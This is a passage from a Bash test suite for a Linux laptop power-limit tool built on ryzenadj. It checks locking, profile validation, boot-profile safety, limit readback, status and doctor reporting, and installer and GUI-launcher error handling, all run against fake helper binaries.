    if (( EUID != 0 )); then
        out="$(env "${FAKE_ENV[@]}" LEGION_POWERCTL_TESTING=0 \
            "$FAKE_CLI" restore-frequency --dry-run)"
        assert_contains 'DRY RUN' "$out" 'unprivileged restore-frequency preview was refused'
    fi
    assert_eq '0' "$(<"$SYSFS/cpufreq/boost")" 'restore-frequency dry run changed boost'
    assert_eq "$before_min" "$(<"$SYSFS/cpufreq/policy0/scaling_min_freq")" \
        'restore-frequency dry run changed minimum frequency'
    assert_eq "$before_max" "$(<"$SYSFS/cpufreq/policy0/scaling_max_freq")" \
        'restore-frequency dry run changed maximum frequency'
    assert_eq "$before_state" "$(<"$STATE/last-apply.env")" \
        'restore-frequency dry run changed the last apply record'
}

case_power_mutations_refuse_a_concurrent_operation() {
    local lock_fd out rc=0
    hold_power_lock_file
    exec {lock_fd}> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    : > "$LOG"

    out="$(exec {lock_fd}>&-; run_cli apply quiet 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'apply did not refuse a concurrent power operation'
    assert_contains 'Another power operation is already running' "$out" \
        'apply did not explain lock contention'
    assert_eq '' "$(<"$LOG")" 'apply invoked a hardware helper before taking the lock'

    rc=0
    out="$(exec {lock_fd}>&-; run_cli restore-frequency 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'restore-frequency did not refuse a concurrent operation'
    assert_eq '2200000' "$(<"$SYSFS/cpufreq/policy0/scaling_min_freq")" \
        'restore-frequency wrote a CPU control before taking the lock'

    rc=0
    out="$(exec {lock_fd}>&-; run_cli baseline --capture 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'baseline capture did not refuse a concurrent operation'
    [[ ! -e "$LIB/stock-limits.env" ]] || \
        assert_eq 'absent' 'created' 'baseline capture wrote while the lock was held'

    flock -u "$lock_fd"
    exec {lock_fd}>&-
    run_cli apply quiet >/dev/null
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" \
        'apply could not proceed after the other operation ended'
}

case_a_blocked_apply_does_not_move_the_boot_profile() {
    local lock_fd out rc before
    before="$(<"$ETC/config.conf")"
    hold_power_lock_file
    exec {lock_fd}>> "$STATE/power-v2.lock"
    flock -n "$lock_fd"

    rc=0
    out="$(exec {lock_fd}>&-; run_cli configure blocked --stapm 40 --slow 45 --fast 50 --temp 70 \
        --select --apply 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'configure --select --apply did not refuse a held lock'
    assert_contains 'Another power operation is already running' "$out" \
        'configure did not explain the lock contention'
    assert_eq "$before" "$(<"$ETC/config.conf")" \
        'a blocked configure --select --apply moved the boot profile'

    rc=0
    out="$(exec {lock_fd}>&-; run_cli select quiet --apply 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'select --apply did not refuse a held lock'
    assert_eq "$before" "$(<"$ETC/config.conf")" 'a blocked select --apply moved the boot profile'

    flock -u "$lock_fd"
    exec {lock_fd}>&-
}

case_a_failed_apply_does_not_move_the_boot_profile() {
    local before
    before="$(<"$ETC/config.conf")"
    LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_FAIL_TEMP=78)
    assert_fails 'select --apply succeeded with a failing ryzenadj' run_cli select quiet --apply
    assert_eq "$before" "$(<"$ETC/config.conf")" 'a failed select --apply moved the boot profile'

    LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_FAIL_TEMP=77)
    assert_fails 'configure --select --apply succeeded with a failing ryzenadj' \
        run_cli configure failing --stapm 40 --slow 45 --fast 50 --temp 77 --select --apply
    assert_eq "$before" "$(<"$ETC/config.conf")" \
        'a failed configure --select --apply moved the boot profile'

    LEGION_TEST_ENV=()
    run_cli select quiet --apply >/dev/null
    assert_file_contains 'ACTIVE_PROFILE=quiet' "$ETC/config.conf" \
        'a successful select --apply did not move the boot profile'
}

case_select_refuses_an_invalid_profile() {
    local before
    before="$(<"$ETC/config.conf")"
    cat > "$PROFILES/inverted.conf" <<'EOF_PROFILE'
STAPM_W=80
SLOW_W=60
FAST_W=70
TEMP_C=80
EOF_PROFILE
    assert_fails 'an invalid profile was selected' run_cli select inverted
    assert_eq "$before" "$(<"$ETC/config.conf")" 'select wrote an invalid boot profile'
    assert_fails 'an invalid profile was selected and applied' run_cli select inverted --apply
    assert_eq "$before" "$(<"$ETC/config.conf")" 'select --apply wrote an invalid boot profile'
}

case_a_powerbench_scratch_profile_cannot_become_the_boot_profile() {
    local before out
    before="$(<"$ETC/config.conf")"
    cp "$PROFILES/quiet.conf" "$PROFILES/powerbench-4242.conf"
    out="$(run_cli select powerbench-4242 2>&1 || true)"
    assert_contains 'scratch profile' "$out" 'select did not explain why it refused a scratch profile'
    assert_fails 'select accepted a scratch profile' run_cli select powerbench-4242 --apply
    assert_fails 'configure --select accepted a scratch profile' \
        run_cli configure powerbench-4242 --stapm 40 --select --apply
    assert_eq "$before" "$(<"$ETC/config.conf")" 'a scratch profile became the boot profile'
    out="$(run_cli apply powerbench-4242 2>&1 || true)"
    assert_contains 'only legion-powerbench applies it' "$out" 'apply ran a scratch profile outside powerbench'
    [[ ! -e "$STATE/last-apply.env" ]] || refute_contains 'PROFILE=powerbench-4242' "$(<"$STATE/last-apply.env")" \
        'apply ran a scratch profile outside powerbench'
    run_cli configure powerbench-4242 --stapm 40 --apply >/dev/null
    assert_file_contains 'PROFILE=powerbench-4242' "$STATE/last-apply.env" \
        'powerbench can no longer apply its scratch profile without selecting it'
}

case_a_scratch_boot_pointer_cannot_be_written_and_boots_balanced_loudly() {
    local before out rc=0 report
    before="$(<"$ETC/config.conf")"
    out="$(run_wizard powerbench-77 '52\n58\n64\n79\n\n\n\n\n\ny\nn\n')"
    assert_contains 'scratch profile' "$out" 'the wizard did not refuse a scratch profile name'
    assert_eq "$before" "$(<"$ETC/config.conf")" 'the wizard made a scratch profile the boot profile'
    assert_eq '' "$(ls "$PROFILES"/powerbench-77.conf 2>/dev/null || true)" 'the refused wizard still wrote the scratch profile'

    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    cp "$PROFILES/quiet.conf" "$PROFILES/powerbench-77.conf"
    printf 'ACTIVE_PROFILE=powerbench-77\n' > "$ETC/config.conf"
    out="$(run_cli apply --boot 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'a scratch boot pointer booted silently'
    assert_contains "scratch profile 'powerbench-77'" "$out" 'the boot did not name the scratch pointer'
    assert_file_contains 'PROFILE=balanced' "$STATE/last-apply.env" \
        'a scratch boot pointer left the machine without limits'
    report="$(run_cli doctor 2>&1 || true)"
    assert_doctor_line WARN Profile "scratch profile 'powerbench-77'" "$report" \
        'doctor did not flag the scratch boot pointer'
    rm -f "$PROFILES/balanced.conf"
    report="$(run_cli doctor 2>&1 || true)"
    assert_doctor_line FAIL Profile "scratch profile 'powerbench-77'" "$report" \
        'with balanced missing, doctor no longer named the scratch boot pointer'
}

case_deleting_balanced_while_it_boots_says_why() {
    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    run_cli select balanced >/dev/null
    local out
    out="$(run_cli delete balanced --force 2>&1 || true)"
    assert_contains 'fallback a forced delete switches boot to' "$out" \
        'deleting the booting balanced blamed a missing balanced'
    refute_contains 'missing or invalid' "$out" 'deleting the booting balanced blamed a missing balanced'
    [[ -f "$PROFILES/balanced.conf" ]] || assert_eq 'kept' 'deleted' 'balanced was deleted'
}

case_delete_waits_for_the_power_lock() {
    local lock_fd rc=0 out
    cp "$PROFILES/quiet.conf" "$PROFILES/victim.conf"
    hold_power_lock_file
    exec {lock_fd}>> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    out="$(exec {lock_fd}>&-; run_cli delete victim 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'delete ran while another power operation held the lock'
    assert_contains 'Another power operation is already running' "$out" 'delete did not explain the lock'
    [[ -f "$PROFILES/victim.conf" ]] || assert_eq 'kept' 'deleted' 'delete removed a profile under a held lock'
    flock -u "$lock_fd"
    exec {lock_fd}>&-
    run_cli delete victim >/dev/null
    [[ ! -e "$PROFILES/victim.conf" ]] || assert_eq 'deleted' 'kept' 'delete failed once the lock was free'
}

case_select_never_points_boot_at_a_profile_deleted_during_its_apply() {
    local before rc=0 out
    cp "$PROFILES/quiet.conf" "$PROFILES/vanishing.conf"
    before="$(<"$ETC/config.conf")"
    cat > "$FAKEBIN/ryzenadj-deleting" <<EOF_FAKE
#!/usr/bin/env bash
rm -f "$PROFILES/vanishing.conf"
exec "$FAKEBIN/ryzenadj" "\$@"
EOF_FAKE
    chmod +x "$FAKEBIN/ryzenadj-deleting"
    out="$(LEGION_TEST_RYZENADJ_BIN="$FAKEBIN/ryzenadj-deleting" run_cli select vanishing --apply 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'select reported success for a profile that no longer exists'
    assert_contains 'was deleted while this command ran' "$out" 'select did not say why boot was left alone'
    assert_eq "$before" "$(<"$ETC/config.conf")" 'select pointed boot at a deleted profile'

    cp "$PROFILES/quiet.conf" "$PROFILES/vanishing.conf"
    rc=0
    LEGION_TEST_RYZENADJ_BIN="$FAKEBIN/ryzenadj-deleting" run_cli configure vanishing --stapm 40 \
        --select --apply >/dev/null 2>&1 || rc=$?
    assert_eq '1' "$rc" 'configure --select reported success for a profile that no longer exists'
    assert_eq "$before" "$(<"$ETC/config.conf")" 'configure --select pointed boot at a deleted profile'
}

case_per_cpu_boost_through_the_real_symlink_layout_is_written_once() {
    rm -f "$SYSFS/cpufreq/boost"
    [[ -L "$SYSFS/cpu0/cpufreq" ]] || assert_eq 'symlink' 'not' 'the fixture lost the real cpuN/cpufreq symlink'
    local out
    out="$(run_cli configure symboost --stapm 50 --slow 55 --fast 60 --temp 80 \
        --boost on --min-mhz unchanged --max-mhz unchanged --epp unchanged --apply 2>&1)"
    refute_contains 'Refusing to write' "$out" 'a per-policy boost write through cpuN/cpufreq was refused'
    assert_eq '1' "$(<"$SYSFS/cpufreq/policy0/boost")" 'the per-policy boost was not written'
    assert_file_contains 'BOOST_APPLIED=yes' "$STATE/last-apply.env" 'boost was not recorded as applied'
    out="$(run_cli apply symboost --dry-run 2>&1)"
    assert_eq '1' "$(grep -c 'DRY RUN: write 1 to .*boost' <<<"$out")" \
        'one policy boost file was written twice, once through its cpuN/cpufreq symlink'
}

case_the_power_lock_is_private_and_never_follows_a_symlink() {
    local target="$FAKE_ROOT/victim" fds="$FAKE_ROOT/child-fds"
    run_cli apply quiet >/dev/null
    assert_eq '600' "$(stat -c %a "$STATE/power-v2.lock")" 'the power lock is readable by other users'

    printf 'keep\n' > "$target"
    rm -f "$STATE/power-v2.lock"
    ln -s "$target" "$STATE/power-v2.lock"
    assert_fails 'apply followed a symlinked lock' run_cli apply quiet
    assert_contains 'symlink' "$(run_cli apply quiet 2>&1 || true)" 'the symlinked lock was not named'
    assert_eq 'keep' "$(<"$target")" 'the symlinked lock target was changed'
    assert_eq '644' "$(stat -c %a "$target")" 'the symlinked lock target was chmodded'

    rm -f "$STATE/power-v2.lock"
    cat > "$FAKEBIN/ryzenadj-fds" <<EOF_FAKE
#!/usr/bin/env bash
for fd in /proc/\$\$/fd/*; do readlink "\$fd"; done >> "$fds" 2>/dev/null
[[ "\${1:-}" != --help ]] || printf '%s\n' "\$1" >> "$FAKE_ROOT/help-calls"
exec "$FAKEBIN/ryzenadj" "\$@"
EOF_FAKE
    chmod +x "$FAKEBIN/ryzenadj-fds"
    LEGION_TEST_RYZENADJ_BIN="$FAKEBIN/ryzenadj-fds" run_cli apply quiet >/dev/null
    assert_file_contains "$FAKE_ROOT" "$fds" 'the fd probe recorded nothing'
    refute_contains 'power-v2.lock' "$(<"$fds")" 'ryzenadj inherited the power lock'

    local dir
    : > "$fds"
    for dir in "$FAKE_ROOT/cand-a" "$FAKE_ROOT/cand-b"; do
        mkdir -p "$dir"
        cp "$FAKEBIN/ryzenadj-fds" "$dir/ryzenadj"
    done
    PATH="$FAKE_ROOT/cand-a:$FAKE_ROOT/cand-b:$PATH" LEGION_TEST_RYZENADJ_BIN='' run_cli apply quiet >/dev/null
    [[ "$(grep -c '^--help' "$FAKE_ROOT/help-calls" 2>/dev/null || true)" -ge 2 ]] || \
        assert_eq 'two or more' 'fewer' 'the two candidates were not both asked for their version'
    refute_contains 'power-v2.lock' "$(<"$fds")" 'ryzenadj --help inherited the power lock'
}

case_configure_names_the_flag_it_could_not_parse() {
    local out rc=0
    out="$(run_cli configure flagtest --nope 5 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'configure accepted an unknown flag'
    assert_contains '--nope' "$out" 'configure did not name the flag it rejected'

    out="$(run_cli configure flagtest --stapm 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'configure accepted a flag with no value'
    assert_contains '--stapm' "$out" 'configure did not name the flag that was missing its value'
}

case_the_gui_launcher_refuses_before_it_execs_anything() {
    local launcher="$ROOT_DIR/bin/legion-powerctl-gui" out rc=0

    cat > "$FAKEBIN/python3" <<'EOF_FAKE'
#!/usr/bin/env bash
exit 0
EOF_FAKE
    chmod +x "$FAKEBIN/python3"
    out="$(DISPLAY='' WAYLAND_DISPLAY='' \
        LEGION_POWERCTL_GUI_ROOT="$FAKE_ROOT/no-such-gui-root" \
        PATH="$FAKEBIN:$PATH" bash "$launcher" 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the launcher started with no GUI package to run'
    assert_contains 'no-such-gui-root' "$out" 'the launcher did not name the root it could not find'

    cat > "$FAKEBIN/python3" <<'EOF_FAKE'
#!/usr/bin/env bash
[[ "$*" == *"import PySide6"* ]] && exit 1
exit 0
EOF_FAKE
    chmod +x "$FAKEBIN/python3"
    rc=0
    out="$(DISPLAY='' WAYLAND_DISPLAY='' \
        PATH="$FAKEBIN:$PATH" bash "$launcher" 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'the launcher started without PySide6'
    assert_contains 'PySide6 is not installed' "$out" \
        'the launcher gave a traceback instead of naming the missing dependency'
}

case_the_launcher_tells_a_graphical_session_and_only_a_graphical_session() {
    local launcher="$ROOT_DIR/bin/legion-powerctl-gui" log="$FAKE_ROOT/notified" tool rc=0

    for tool in kdialog zenity notify-send; do
        cat > "$FAKEBIN/$tool" <<EOF_FAKE
#!/bin/sh
printf '%s\n' "$tool" >> "$log"
EOF_FAKE
        chmod +x "$FAKEBIN/$tool"
    done
    cat > "$FAKEBIN/python3" <<'EOF_FAKE'
#!/usr/bin/env bash
exit 0
EOF_FAKE
    chmod +x "$FAKEBIN/python3"

    : > "$log"
    DISPLAY='' WAYLAND_DISPLAY='' \
        LEGION_POWERCTL_GUI_ROOT="$FAKE_ROOT/no-such-gui-root" \
        PATH="$FAKEBIN:$PATH" bash "$launcher" >/dev/null 2>&1 || rc=$?
    assert_eq '1' "$rc" 'the launcher started with no GUI package to run'
    assert_eq '' "$(cat "$log")" 'the launcher raised a desktop notification with no session'

    rc=0
    DISPLAY=':99' WAYLAND_DISPLAY='' \
        LEGION_POWERCTL_GUI_ROOT="$FAKE_ROOT/no-such-gui-root" \
        PATH="$FAKEBIN:$PATH" bash "$launcher" >/dev/null 2>&1 || rc=$?
    assert_eq '1' "$rc" 'the launcher started with no GUI package to run'
    assert_eq 'kdialog' "$(cat "$log")" 'the launcher failed without telling the session'
}

case_the_installers_parse_their_arguments_before_they_touch_the_system() {
    local script out rc parse_end sudo_line
    for script in install.sh uninstall.sh; do
        sudo_line="$(grep -n 'command -v sudo' "$ROOT_DIR/$script" | head -1 | cut -d: -f1)"
        assert_match "$sudo_line" '[0-9]*' "$script no longer looks for sudo where this case expects"
        if [[ "$script" == "install.sh" ]]; then
            parse_end="$(grep -n '^done$' "$ROOT_DIR/$script" | head -1 | cut -d: -f1)"
        else
            parse_end="$(grep -n 'Usage: ./uninstall.sh' "$ROOT_DIR/$script" | head -1 | cut -d: -f1)"
        fi
        assert_eq 'before' \
            "$( (( parse_end < sudo_line )) && printf 'before' || printf 'after' )" \
            "$script starts using sudo before it has finished parsing its arguments"

        rc=0
        out="$(bash "$ROOT_DIR/$script" --definitely-not-an-option 2>&1)" || rc=$?
        assert_eq '2' "$rc" "$script did not exit 2 on an unknown option"
        assert_contains 'Usage' "$out" "$script rejected an option without printing its usage"
    done

    rc=0
    out="$(bash "$ROOT_DIR/install.sh" --help 2>&1)" || rc=$?
    assert_eq '0' "$rc" 'install.sh --help did not exit 0'
    assert_contains '--no-gui' "$out" 'install.sh --help did not list its options'
    assert_contains 'definitely-not-an-option' \
        "$(bash "$ROOT_DIR/install.sh" --definitely-not-an-option 2>&1 || true)" \
        'install.sh did not name the option it rejected'
}

case_a_shipped_profile_leaves_the_ceiling_and_boost_alone() {
    printf '5900000\n' > "$SYSFS/cpufreq/policy0/amd_pstate_max_freq"
    printf '3200000\n' > "$SYSFS/cpufreq/policy0/scaling_max_freq"
    printf '0\n' > "$SYSFS/cpufreq/boost"
    run_cli apply quiet >/dev/null
    assert_eq '3200000' "$(<"$SYSFS/cpufreq/policy0/scaling_max_freq")" \
        "applying 'quiet' raised the frequency ceiling it was asked to cap"
    assert_eq '0' "$(<"$SYSFS/cpufreq/boost")" \
        "applying 'quiet' force-enabled boost"
    # balanced-plus deliberately does the opposite: boost on, stock ceiling.
    run_cli apply balanced-plus >/dev/null
    assert_eq '1' "$(<"$SYSFS/cpufreq/boost")" \
        "applying 'balanced-plus' did not enable boost"
    assert_eq '5900000' "$(<"$SYSFS/cpufreq/policy0/scaling_max_freq")" \
        "applying 'balanced-plus' did not restore the stock ceiling"
}

case_a_profile_that_raises_the_ceiling_says_so() {
    printf '5900000\n' > "$SYSFS/cpufreq/policy0/amd_pstate_max_freq"
    printf '3200000\n' > "$SYSFS/cpufreq/policy0/scaling_max_freq"
    run_cli configure widening --stapm 50 --slow 55 --fast 60 --temp 80 \
        --min-mhz unchanged --max-mhz stock --boost unchanged --epp unchanged >/dev/null
    local output
    output="$(run_cli apply widening 2>&1)"
    assert_contains 'raised the ceiling from 3200 MHz to 5900 MHz' "$output" \
        'raising the frequency ceiling was not reported'
}

case_apply_fails_when_the_limits_do_not_read_back() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_TCTL=95)
    local output rc=0
    output="$(run_cli apply balanced-plus 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'an apply whose limits did not take still exited 0'
    assert_contains 'Tctl wanted 72, reads 95' "$output" \
        'the drift was not named'
    if grep -q 'applied successfully' <<<"$output"; then
        printf 'FAIL: apply claimed success while the limits read back wrong:\n%s\n' "$output" >&2
        exit 1
    fi
    assert_contains 'RESULT=partial' "$(<"$STATE/last-apply.env")" \
        'the runtime record says the apply was complete'
}

case_doctor_reports_limits_that_drifted_from_the_profile() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_TCTL=95)
    local report rc=0
    report="$(run_cli doctor 2>&1)" || rc=$?
    assert_doctor_line FAIL Limits 'Tctl wanted 72, reads 95' "$report" \
        'doctor did not report the limits drifting from the active profile'
    assert_eq '1' "$rc" 'doctor exited 0 with the limits not in force'
}

case_status_names_a_failed_boot_apply_that_left_no_record() {
    local text json
    local -a LEGION_TEST_ENV=(LEGION_FAKE_SERVICE_ACTIVE=failed)
    rm -f "$STATE/last-apply.env"
    text="$(run_cli status 2>&1)"
    assert_contains 'the boot service failed, and no apply is recorded for this boot' "$text" \
        'status called a failed boot apply normal'
    assert_contains "journalctl -b -u legion-powerctl.service" "$text" \
        'status did not say where the failure is recorded'
    refute_contains 'normal immediately after reboot' "$text" \
        'status still called the missing record normal'
    json="$(run_cli status --json)"
    assert_contains '"active":"failed"' "$json" 'status --json lost the failed service state'

    printf 'PROFILE=balanced-plus\nRESULT=partial\n' > "$STATE/last-apply.env"
    LEGION_TEST_ENV=(LEGION_FAKE_SERVICE_ACTIVE=failed)
    text="$(run_cli status 2>&1)"
    assert_contains 'INCOMPLETE (RESULT=partial)' "$text" \
        'status hid a partial apply record behind the failed service'
    refute_contains 'no runtime record' "$text" 'status denied a record that exists'
    rm -f "$STATE/last-apply.env"

    local state
    for state in inactive activating active; do
        LEGION_TEST_ENV=(LEGION_FAKE_SERVICE_ACTIVE="$state")
        text="$(run_cli status 2>&1)"
        assert_contains 'normal immediately after reboot' "$text" \
            "status blamed a service that is $state, not failed"
    done
}

case_enable_succeeds_once_the_restart_put_the_limits_in_force() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RESTART_APPLIES="$FAKE_CLI")
    local output rc=0
    printf 'stapm=45000\nslow=50000\nfast=55000\ntctl=95\n' > "$RYZENADJ_STATE"
    output="$(run_cli enable 2>&1)" || rc=$?
    assert_eq '0' "$rc" "enable failed although the restart applied the limits: $output"
    assert_doctor_line WARN Limits 'enabling the service applies them' "$output" \
        'enable did not warn about the limits it was about to apply'
    assert_contains 'is enabled and the active profile was applied' "$output" \
        'enable did not report the apply'
}

case_enable_does_not_fail_on_limits_it_cannot_read_back() {
    local knob output rc
    for knob in LEGION_FAKE_RYZENADJ_EMPTY_TABLE=1 LEGION_FAKE_RYZENADJ_NO_INFO=1 \
                LEGION_FAKE_RYZENADJ_OMIT=tctl-temp; do
        local -a LEGION_TEST_ENV=("$knob")
        rc=0
        output="$(run_cli enable 2>&1)" || rc=$?
        assert_eq '0' "$rc" "enable failed on an unreadable readback ($knob): $output"
        assert_contains 'is enabled and reported success; ' "$output" \
            "enable did not finish with $knob"
        refute_contains 'the active profile was applied' "$output" \
            "enable claimed an apply it could not read back ($knob)"
    done
    for knob in LEGION_FAKE_RYZENADJ_EMPTY_TABLE=1 LEGION_FAKE_RYZENADJ_NO_INFO=1; do
        local -a LEGION_TEST_ENV=("$knob")
        output="$(run_cli enable --force 2>&1)"
        assert_contains 'the limits could not be read back' "$output" \
            "enable did not say the limits were unread ($knob)"
    done
    LEGION_TEST_RYZENADJ_BIN=/nonexistent/ryzenadj
    local -a LEGION_TEST_ENV=()
    output="$(run_cli enable --force 2>&1)"
    assert_contains 'the limits could not be read back' "$output" \
        'enable claimed an apply although it found no ryzenadj to read the limits with'
    unset LEGION_TEST_RYZENADJ_BIN
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_OMIT=tctl-temp)
    output="$(run_cli enable --force 2>&1)"
    assert_contains 'not read back: Tctl.' "$output" 'enable did not name the limit it could not read back'
}

case_enable_fails_when_the_restart_did_not_run_the_service() {
    local state output rc
    for state in inactive failed activating; do
        local -a LEGION_TEST_ENV=(LEGION_FAKE_SERVICE_ACTIVE="$state")
        rc=0
        : > "$LOG"
        output="$(run_cli enable --force 2>&1)" || rc=$?
        assert_eq '1' "$rc" "enable reported success with the service $state: $output"
        assert_contains "is enabled, but it is not active: its state is '$state'" "$output" \
            "enable did not name the $state service"
        refute_contains 'the active profile was applied' "$output" \
            "enable claimed an apply with the service $state"
        assert_file_contains 'systemctl restart legion-powerctl.service' "$LOG" \
            'enable did not restart the service before checking it'
    done
}

case_enable_force_reads_back_the_boot_profile_not_the_default() {
    local output rc=0
    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    grep -q '^ACTIVE_PROFILE=balanced-plus$' "$ETC/config.conf" \
        || { printf 'FAIL: the fixture no longer boots balanced-plus\n' >&2; exit 1; }
    output="$(run_cli enable --force 2>&1)" || rc=$?
    assert_eq '0' "$rc" "enable --force compared the limits with the wrong profile: $output"

    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_TCTL=95)
    rc=0
    output="$(run_cli enable --force 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'enable --force missed limits that are not in force'
    assert_contains 'Tctl wanted 72, reads 95' "$output" \
        'enable --force did not compare against the boot profile'
}

case_enable_names_a_boot_service_that_failed_to_start() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RESTART_FAILS=1)
    local output rc=0
    : > "$LOG"
    output="$(run_cli enable 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'enable exited 0 although the service failed to start'
    assert_contains 'is enabled, but it reported a failure' "$output" \
        'enable did not say the service is enabled and failed'
    assert_contains 'journalctl -b -u legion-powerctl.service' "$output" \
        'enable did not say where the failure is recorded'
    refute_contains 'the active profile was applied' "$output" \
        'enable claimed an apply the service did not report'
    assert_file_contains 'systemctl enable legion-powerctl.service' "$LOG" \
        'the service was not enabled before the restart'
}

case_enable_is_not_refused_for_limits_it_is_about_to_apply() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_TCTL=95)
    local output rc=0
    : > "$LOG"
    output="$(run_cli enable 2>&1)" || rc=$?
    assert_eq '1' "$rc" "enable reported success although the limits never took: $output"
    assert_contains 'the limits are still not in force: ' "$output" \
        'enable did not name the limits that are still wrong after the restart'
    assert_contains 'Tctl wanted 72, reads 95' "$output" 'the remaining drift was not named'
    refute_contains 'the active profile was applied' "$output" \
        'enable claimed the profile was applied while the limits are wrong'
    assert_doctor_line WARN Limits 'Tctl wanted 72, reads 95' "$output" \
        'enable did not report the limits it is about to apply as a warning'
    assert_file_contains 'systemctl restart legion-powerctl.service' "$LOG" \
        'enable did not restart the service'
}

case_an_unreadable_ryzenadj_table_is_unverified_not_fatal() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_EMPTY_TABLE=1 LEGION_FAKE_RYZENADJ_NO_SMU=1)
    local out rc=0
    out="$(run_cli apply balanced-plus 2>&1)" || rc=$?
    assert_eq '0' "$rc" 'an unverifiable apply exited nonzero'
    assert_contains 'no compatible ryzen_smu kernel module found' "$out" \
        'the ryzenadj stderr about the missing module was swallowed'
    assert_contains 'this apply is unverified' "$out" \
        'an unreadable limits table did not produce the unverified warning'
    assert_contains 'applied successfully' "$out" 'an unverified apply was treated as a failure'
    assert_file_contains 'VERIFIED=unknown' "$STATE/last-apply.env" \
        'the runtime record claims the limits were verified'
}

fresh_boot() {
    rm -f "$STATE/last-apply.env" "$STATE/smu-written" "$RYZENADJ_STATE"
    rm -rf "$LIB"
}

counting_ryzenadj() {
    local calls="$FAKE_ROOT_DIR/ryzenadj-calls"
    : > "$calls"
    {
        printf '#!/usr/bin/env bash\n'
        printf 'printf "%%s\\n" "$*" >> %q\n' "$calls"
        printf 'exec %q "$@"\n' "$FAKEBIN/ryzenadj"
    } > "$FAKE_ROOT_DIR/counting-ryzenadj"
    chmod +x "$FAKE_ROOT_DIR/counting-ryzenadj"
    printf '%s' "$FAKE_ROOT_DIR/counting-ryzenadj"
}

run_wizard() {
    local name="$1" answers="$2"
    shift 2
    {
        printf '#!/usr/bin/env bash\n'
        printf 'exec env'
        printf ' %q' "${FAKE_ENV[@]}" "LEGION_POWERCTL_RYZENADJ_BIN=$FAKEBIN/ryzenadj" "$@"
        printf ' %q wizard %q\n' "$FAKE_CLI" "$name"
    } > "$FAKE_ROOT_DIR/wizard-run.sh"
    chmod +x "$FAKE_ROOT_DIR/wizard-run.sh"
    printf '%b' "$answers" | timeout 30 script -qec "$FAKE_ROOT_DIR/wizard-run.sh" /dev/null 2>&1 || \
        printf 'WIZARD_EXIT=%s\n' "$?"
}

case_a_partial_readback_is_not_reported_as_confirmed() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_OMIT='slow-limit fast-limit tctl-temp')
    local out rc=0
    out="$(run_cli apply balanced-plus 2>&1)" || rc=$?
    assert_eq '0' "$rc" 'a partly read back apply exited nonzero'
    refute_contains 'RyzenAdj limits confirmed' "$out" \
        'apply said the limits were confirmed when only STAPM was read back'
    assert_contains 'did not read back Slow PPT, Fast PPT, Tctl' "$out" \
        'the limits that were not read back were not named'
    assert_file_contains 'VERIFIED=partial' "$STATE/last-apply.env" \
        'the runtime record does not say the readback was partial'
    assert_contains 'Last successful apply (limits only partly read back):' "$(run_cli status)" \
        'status did not say the readback was partial'

    local report
    report="$(run_cli doctor 2>&1 || true)"
    assert_doctor_line WARN Limits 'did not read back Slow PPT, Fast PPT, Tctl' "$report" \
        'doctor reported partly read back limits as in force'
}

case_a_child_exit_126_or_127_leaves_as_1() {
    local out rc code
    for code in 126 127; do
        local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_SET_RC="$code")
        rc=0
        out="$(run_cli configure partial --stapm 40 --slow 45 --fast 50 --temp 77 --apply 2>&1)" \
            || rc=$?
        assert_eq '1' "$rc" "a ryzenadj exit $code passed through, which pkexec callers read as cancelled"
        assert_contains 'Saved profile' "$out" 'the save before the failed apply was not reported'
    done

    printf '#!/bin/sh\nexit 127\n' > "$FAKEBIN/systemctl-127"
    chmod +x "$FAKEBIN/systemctl-127"
    local -a LEGION_TEST_ENV=(LEGION_POWERCTL_SYSTEMCTL_BIN="$FAKEBIN/systemctl-127")
    rc=0
    run_cli disable >/dev/null 2>&1 || rc=$?
    assert_eq '1' "$rc" 'a systemctl exit 127 passed through disable'
}

case_a_nan_readback_is_unread_not_drift() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_NAN='tctl-temp')
    local out rc=0
    out="$(run_cli apply balanced-plus 2>&1)" || rc=$?
    assert_eq '0' "$rc" 'a nan readback failed the apply, so the boot unit would fail every boot'
    refute_contains 'did not take' "$out" 'a nan readback was reported as drift'
    assert_contains 'did not read back Tctl' "$out" 'the nan limit was not named as unread'
    assert_file_contains 'RESULT=ok' "$STATE/last-apply.env" 'a nan readback recorded a partial apply'
    assert_file_contains 'VERIFIED=partial' "$STATE/last-apply.env" \
        'a nan readback was recorded as verified'

    LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_NAN='stapm-limit slow-limit fast-limit tctl-temp')
    rc=0
    out="$(run_cli apply balanced-plus 2>&1)" || rc=$?
    assert_eq '0' "$rc" 'an all-nan readback failed the apply'
    assert_file_contains 'VERIFIED=unknown' "$STATE/last-apply.env" \
        'an all-nan readback was recorded as anything but unknown'
